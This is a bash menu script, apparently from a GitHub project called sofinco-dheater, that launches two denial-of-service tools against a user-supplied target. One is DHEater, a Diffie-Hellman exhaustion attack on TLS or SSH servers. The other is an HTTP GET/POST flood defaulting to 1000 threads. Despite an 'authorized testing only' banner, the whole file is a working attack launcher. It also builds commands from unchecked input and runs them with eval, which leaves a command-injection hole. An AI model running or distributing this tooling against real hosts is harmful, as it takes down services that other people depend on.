#!/bin/bash

# Sofinco-DHEater Wrapper Script
# Author: Sofinco (@levouinse)
# Repository: https://github.com/levouinse/sofinco-dheater

SCRIPT_DIR="$( cd "$( dirname "${BASH_SOURCE[0]}" )" && pwd )"

show_banner() {
    echo "╔═══════════════════════════════════════════════════════════════╗"
    echo "║           Sofinco-DHEater v1.0                                ║"
    echo "║       Combined Security Testing Tool                          ║"
    echo "╚═══════════════════════════════════════════════════════════════╝"
    echo "Author: Sofinco (@levouinse)"
    echo "Repo: github.com/levouinse/sofinco-dheater"
    echo ""
    echo "⚠️  FOR AUTHORIZED TESTING ONLY ⚠️"
    echo ""
}

show_menu() {
    echo "Select Tool:"
    echo "1) DHEater (TLS/SSH Attack)"
    echo "2) HTTP Flood (GET/POST)"
    echo "3) Exit"
    echo ""
    read -p "Choice [1-3]: " choice
    
    case $choice in
        1)
            run_dheater
            ;;
        2)
            run_httpflood
            ;;
        3)
            echo "Exiting..."
            exit 0
            ;;
        *)
            echo "Invalid choice!"
            show_menu
            ;;
    esac
}

run_dheater() {
    echo ""
    echo "=== DHEater Configuration ==="
    
    read -p "Protocol (tls/ssh): " protocol
    read -p "Target (e.g., example.com:443): " target
    read -p "Thread count [10]: " threads
    threads=${threads:-10}
    read -p "Key size (optional, press enter to skip): " keysize
    
    cmd="dheat --protocol $protocol --thread-num $threads"
    
    if [ ! -z "$keysize" ]; then
        cmd="$cmd --key-size $keysize"
    fi
    
    cmd="$cmd ${protocol}://${target}"
    
    echo ""
    echo "Running: $cmd"
    echo ""
    read -p "Press Enter to start attack (Ctrl+C to cancel)..."
    
    eval $cmd
}

run_httpflood() {
    echo ""
    echo "=== HTTP Flood Configuration ==="
    
    read -p "Target URL (e.g., https://example.com): " url
    read -p "Threads [1000]: " threads
    threads=${threads:-1000}
    read -p "Mode (get/post): " mode
    read -p "Duration in seconds [60]: " duration
    duration=${duration:-60}
    read -p "Custom header file (or 'nil' for default): " header
    header=${header:-nil}
    
    cmd="$SCRIPT_DIR/golang-httpflood/httpflood $url $threads $mode $duration $header"
    
    echo ""
    echo "Running: $cmd"
    echo ""
    read -p "Press Enter to start attack (Ctrl+C to cancel)..."
    
    # Set ulimit for Linux
    if [[ "$OSTYPE" == "linux-gnu"* ]]; then
        ulimit -n 999999 2>/dev/null || echo "Warning: Could not set ulimit"
    fi
    
    eval $cmd
}

# Main
show_banner

# Check if tools are installed
if ! command -v dheat &> /dev/null; then
    echo "Error: DHEater not installed. Run './install.sh' first."
    exit 1
fi

if [ ! -f "$SCRIPT_DIR/golang-httpflood/httpflood" ]; then
    echo "Error: HTTP Flood not built. Run './install.sh' first."
    exit 1
fi

show_menu

